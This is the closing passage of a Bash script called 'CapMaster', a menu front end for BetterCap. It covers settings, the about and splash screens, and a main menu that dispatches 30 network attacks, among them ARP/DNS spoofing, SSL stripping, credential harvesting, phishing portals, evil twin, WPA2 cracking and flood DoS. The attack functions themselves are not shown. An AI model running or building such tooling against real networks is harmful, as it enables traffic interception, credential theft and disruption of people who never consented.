    if [ -f "$cf" ] && [ -s "$cf" ]; then
        print_success "Saved: $cf"
        confirm_action "View?" && cat "$cf"
    fi
    press_enter
}

# ─── Settings Menu ────────────────────────────────────────────────────────────
settings_menu() {
    while true; do
        clear; draw_header
        echo -e "\n  ${BOLD}${CYAN}▌ Settings & Configuration${RESET}\n"
        echo -e "  ${YELLOW}[1]${RESET}  Select Network Interface"
        echo -e "  ${YELLOW}[2]${RESET}  Scan & Select Target"
        echo -e "  ${YELLOW}[3]${RESET}  Set Target Manually"
        echo -e "  ${YELLOW}[4]${RESET}  Set Gateway Manually"
        echo -e "  ${YELLOW}[5]${RESET}  Re-detect Gateway"
        echo -e "  ${YELLOW}[6]${RESET}  View Current Settings"
        echo -e "  ${YELLOW}[7]${RESET}  View Attack Log"
        echo -e "  ${YELLOW}[8]${RESET}  View Saved Reports"
        echo -e "  ${YELLOW}[9]${RESET}  Clear Log"
        echo -e "  ${YELLOW}[10]${RESET} Update BetterCap"
        echo -e "  ${YELLOW}[11]${RESET} Install Optional Tools"
        echo -e "  ${YELLOW}[0]${RESET}  Back to Main Menu"
        echo ""
        echo -n -e "  ${BOLD}Select [0-11]: ${RESET}"
        read -r s

        case "$s" in
            1) select_interface ;;
            2) scan_network ;;
            3)
                echo -n -e "  ${BOLD}Target IP: ${RESET}";           read -r TARGET_IP
                echo -n -e "  ${BOLD}Target MAC (optional): ${RESET}"; read -r TARGET_MAC
                print_success "Target: $TARGET_IP"; sleep 1 ;;
            4)
                echo -n -e "  ${BOLD}Gateway IP: ${RESET}"; read -r GATEWAY_IP
                GATEWAY_MAC=$(get_gateway_mac "$GATEWAY_IP")
                print_success "Gateway: $GATEWAY_IP ${DIM}($GATEWAY_MAC)${RESET}"; sleep 1 ;;
            5)
                print_step "Re-detecting gateway for $IFACE..."
                GATEWAY_IP=$(get_gateway "$IFACE")
                GATEWAY_MAC=$(get_gateway_mac "$GATEWAY_IP")
                if [ -n "$GATEWAY_IP" ]; then
                    print_success "Gateway: ${CYAN}$GATEWAY_IP${RESET} ${DIM}($GATEWAY_MAC)${RESET}"
                else
                    print_error "Could not detect gateway!"
                fi
                sleep 2 ;;
            6)
                clear; draw_header
                echo -e "\n  ${BOLD}Configuration:${RESET}\n"
                echo -e "  ${CYAN}Interface:${RESET}   ${IFACE:-Not Set}"
                echo -e "  ${CYAN}Target IP:${RESET}   ${TARGET_IP:-Not Set}"
                echo -e "  ${CYAN}Target MAC:${RESET}  ${TARGET_MAC:-Not Set}"
                echo -e "  ${CYAN}Gateway IP:${RESET}  ${GATEWAY_IP:-Not Set}"
                echo -e "  ${CYAN}Gateway MAC:${RESET} ${GATEWAY_MAC:-Not Set}"
                echo -e "  ${CYAN}Attacks Run:${RESET} $ATTACK_COUNT"
                echo -e "  ${CYAN}Log File:${RESET}    $LOG_FILE"
                echo -e "  ${CYAN}Reports:${RESET}     $REPORT_DIR"
                echo -e "  ${CYAN}Captures:${RESET}    $CAPTURE_DIR"
                press_enter ;;
            7)
                clear
                if [ -f "$LOG_FILE" ] && [ -s "$LOG_FILE" ]; then tail -80 "$LOG_FILE"
                else print_info "Log empty"; fi
                press_enter ;;
            8)
                clear
                echo -e "  ${BOLD}Reports ($REPORT_DIR):${RESET}"
                ls -lh "$REPORT_DIR" 2>/dev/null || print_info "None"
                echo ""
                echo -e "  ${BOLD}Captures ($CAPTURE_DIR):${RESET}"
                ls -lh "$CAPTURE_DIR" 2>/dev/null || print_info "None"
                press_enter ;;
            9)
                confirm_action "Clear log?" && { > "$LOG_FILE"; print_success "Cleared!"; }
                sleep 1 ;;
            10)
                print_step "Updating BetterCap..."
                apt-get install --only-upgrade bettercap 2>/dev/null && \
                    print_success "Updated!" || print_error "Update failed"
                press_enter ;;
            11)
                print_step "Installing optional tools..."
                apt-get install -y aircrack-ng hashcat john tshark \
                    hping3 macchanger dnsutils 2>/dev/null
                print_success "Done!"; press_enter ;;
            0) return ;;
            *) print_error "Invalid!"; sleep 1 ;;
        esac
    done
}

# ─── About ────────────────────────────────────────────────────────────────────
show_about() {
    clear; draw_header
    echo -e "\n  ${BOLD}${CYAN}About CapMaster v${VERSION}${RESET}\n"
    echo -e "  ${WHITE}Version:${RESET}  $VERSION"
    echo -e "  ${WHITE}Purpose:${RESET}  Educational / Authorized Penetration Testing"
    echo ""
    echo -e "  ${BOLD}${YELLOW}Changelog:${RESET}"
    echo -e "  ${GREEN}[✔]${RESET} Caplet empty value error fixed"
    echo -e "  ${GREEN}[✔]${RESET} Gateway IP detection - 4-method fallback"
    echo -e "  ${GREEN}[✔]${RESET} CTRL+C during scan kills nmap cleanly"
    echo -e "  ${GREEN}[✔]${RESET} CTRL+C during attacks stops cleanly"
    echo -e "  ${GREEN}[✔]${RESET} 30 attacks total"
    echo -e "  ${GREEN}[✔]${RESET} Auto credential grab + phishing portals"
    echo ""
    echo -e "  ${RED}${BOLD}⚠  DISCLAIMER:${RESET}"
    echo -e "  ${DIM}  Educational and authorized testing only.${RESET}"
    echo ""
    press_enter
}

# ─── Splash ───────────────────────────────────────────────────────────────────
show_splash() {
    clear
    echo -e "${CYAN}"
    sleep 0.1
    echo '   ██████╗ █████╗ ██████╗ ███╗   ███╗ █████╗ ███████╗████████╗███████╗██████╗ '
    sleep 0.05
    echo '  ██╔════╝██╔══██╗██╔══██╗████╗ ████║██╔══██╗██╔════╝╚══██╔══╝██╔════╝██╔══██╗'
    sleep 0.05
    echo '  ██║     ███████║██████╔╝██╔████╔██║███████║███████╗   ██║   █████╗  ██████╔╝'
    sleep 0.05
    echo '  ██║     ██╔══██║██╔═══╝ ██║╚██╔╝██║██╔══██║╚════██║   ██║   ██╔══╝  ██╔══██╗'
    sleep 0.05
    echo '  ╚██████╗██║  ██║██║     ██║ ╚═╝ ██║██║  ██║███████║   ██║   ███████╗██║  ██║'
    sleep 0.05
    echo '   ╚═════╝╚═╝  ╚═╝╚═╝     ╚═╝     ╚═╝╚═╝  ╚═╝╚══════╝   ╚═╝   ╚══════╝╚═╝  ╚═╝'
    echo -e "${RESET}"
    echo ""
    echo -e "  ${DIM}          Advanced BetterCap Menu Interface - Version $VERSION${RESET}"
    echo -e "  ${DIM}               For Authorized Penetration Testing Only${RESET}"
    echo ""
    echo -ne "  ${CYAN}Loading: [${RESET}"
    for i in $(seq 1 40); do echo -ne "${GREEN}█${RESET}"; sleep 0.02; done
    echo -e "${CYAN}]${RESET}"
    echo ""
    sleep 0.5
}

# ─── Main Menu ────────────────────────────────────────────────────────────────
main_menu() {
    while true; do
        clear; draw_header

        draw_section "Network Attacks" "$MAGENTA"
        draw_menu_item "1"  "ARP Spoofing / MITM"      "Intercept traffic"              "$RED"
        draw_menu_item "2"  "DNS Spoofing"              "Redirect domain lookups"        "$RED"
        draw_menu_item "3"  "Network Sniffer"           "4 modes - capture packets"      "$YELLOW"
        draw_menu_item "4"  "HTTP/HTTPS Proxy"          "SSL strip & JS inject"          "$YELLOW"
        draw_menu_item "5"  "WiFi Attacks"              "Deauth, handshake, evil AP"     "$CYAN"
        draw_menu_item "6"  "HTTPS Downgrade"           "Force HTTP connections"         "$RED"
        draw_menu_item "7"  "Credential Harvesting"     "HTTP/FTP/Telnet/All"            "$RED"
        draw_menu_item "8"  "Network Recon"             "Host & service discovery"       "$GREEN"
        draw_menu_item "9"  "DHCP Spoofing"             "Rogue DHCP server"              "$MAGENTA"
        draw_menu_item "10" "TCP Proxy"                 "TCP transparent proxy"          "$MAGENTA"
        draw_menu_item "11" "Event Monitor"             "Real-time events"               "$GREEN"
        draw_menu_item "12" "BLE Scanner"               "Bluetooth LE"                   "$CYAN"
        draw_menu_item "13" "HID Attack"                "BLE keystroke inject"           "$RED"
        draw_menu_item "14" "REST API Server"           "BetterCap WebUI"                "$WHITE"
        draw_menu_item "15" "Custom Caplet"             "Run custom commands"            "$WHITE"

        draw_section "Advanced Attacks" "$CYAN"
        draw_menu_item "16" "Multi-Target ARP"          "MITM multiple hosts"            "$MAGENTA"
        draw_menu_item "17" "Session Hijacking"         "Cookie & token capture"         "$RED"
        draw_menu_item "18" "SSL Strip + Cred Grab"     "Auto credential extraction"     "$RED"
        draw_menu_item "19" "DNS Phishing Portal"       "Fake login pages"               "$RED"
        draw_menu_item "20" "Evil Twin + Portal"        "Rogue AP + captive portal"      "$RED"
        draw_menu_item "21" "Port Scanner"              "5 scan modes + reports"         "$CYAN"
        draw_menu_item "22" "OS Fingerprinting"         "Detect target OS"               "$CYAN"
        draw_menu_item "23" "SMB Enumeration"           "Windows net enumeration"        "$CYAN"
        draw_menu_item "24" "DNS Recon"                 "Enumerate DNS records"          "$CYAN"
        draw_menu_item "25" "WiFi Handshake + Crack"    "Capture & crack WPA2"           "$RED"
        draw_menu_item "26" "ARP DoS"                   "Disconnect from network"        "$RED"
        draw_menu_item "27" "ICMP Flood"                "Ping flood attack"              "$RED"
        draw_menu_item "28" "BeEF Hook Inject"          "Inject BeEF into pages"         "$MAGENTA"
        draw_menu_item "29" "Bandwidth Limiter"         "Throttle target speed"          "$CYAN"
        draw_menu_item "30" "Sniff All Credentials"     "Multi-protocol cred grab"       "$RED"

        draw_section "Tools & Settings" "$DIM"
        draw_menu_item "31" "Settings / Config"         "Interface, targets, tools"      "$WHITE"
        draw_menu_item "32" "Scan & Set Target"         "Discover network targets"       "$WHITE"
        draw_menu_item "33" "About CapMaster"           "Version & info"                 "$DIM"
        draw_menu_item "0"  "Exit"                      "Quit CapMaster"                 "$RED"

        echo ""
        echo -e "  ${DIM}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${RESET}"
        echo -n -e "  ${BOLD}${WHITE}Select Attack [0-33]: ${RESET}"
        read -r mc

        case "$mc" in
            1)  attack_arp_spoof ;;
            2)  attack_dns_spoof ;;
            3)  attack_sniffer ;;
            4)  attack_http_proxy ;;
            5)  attack_wifi ;;
            6)  attack_https_downgrade ;;
            7)  attack_credential_harvest ;;
            8)  attack_network_recon ;;
            9)  attack_dhcp_spoof ;;
            10) attack_tcp_proxy ;;
            11) attack_event_monitor ;;
            12) attack_ble_scan ;;
            13) attack_hid ;;
            14) attack_rest_api ;;
            15) attack_custom_caplet ;;
            16) attack_multi_arp ;;
            17) attack_session_hijack ;;
            18) attack_ssl_cred_grab ;;
            19) attack_dns_phishing ;;
            20) attack_evil_twin_portal ;;
            21) attack_port_scan ;;
            22) attack_os_fingerprint ;;
            23) attack_smb_enum ;;
            24) attack_dns_recon ;;
            25) attack_wifi_crack ;;
            26) attack_arp_dos ;;
            27) attack_icmp_flood ;;
            28) attack_beef_hook ;;
            29) attack_bandwidth_limit ;;
            30) attack_sniff_all_creds ;;
            31) settings_menu ;;
            32) scan_network ;;
            33) show_about ;;
            0)
                echo ""
                print_warning "Exiting CapMaster..."
                stop_attack; kill_nmap
                cleanup_temp; restore_iptables
                echo -e "\n  ${GREEN}${BOLD}Goodbye! Stay Ethical.${RESET}\n"
                exit 0 ;;
            "") ;;
            *) print_error "Invalid: $mc"; sleep 1 ;;
        esac
    done
}

# ─── Entry Point ──────────────────────────────────────────────────────────────
main() {
    show_splash
    check_dependencies
    init_temp
    select_interface
    main_menu
}

main "$@"
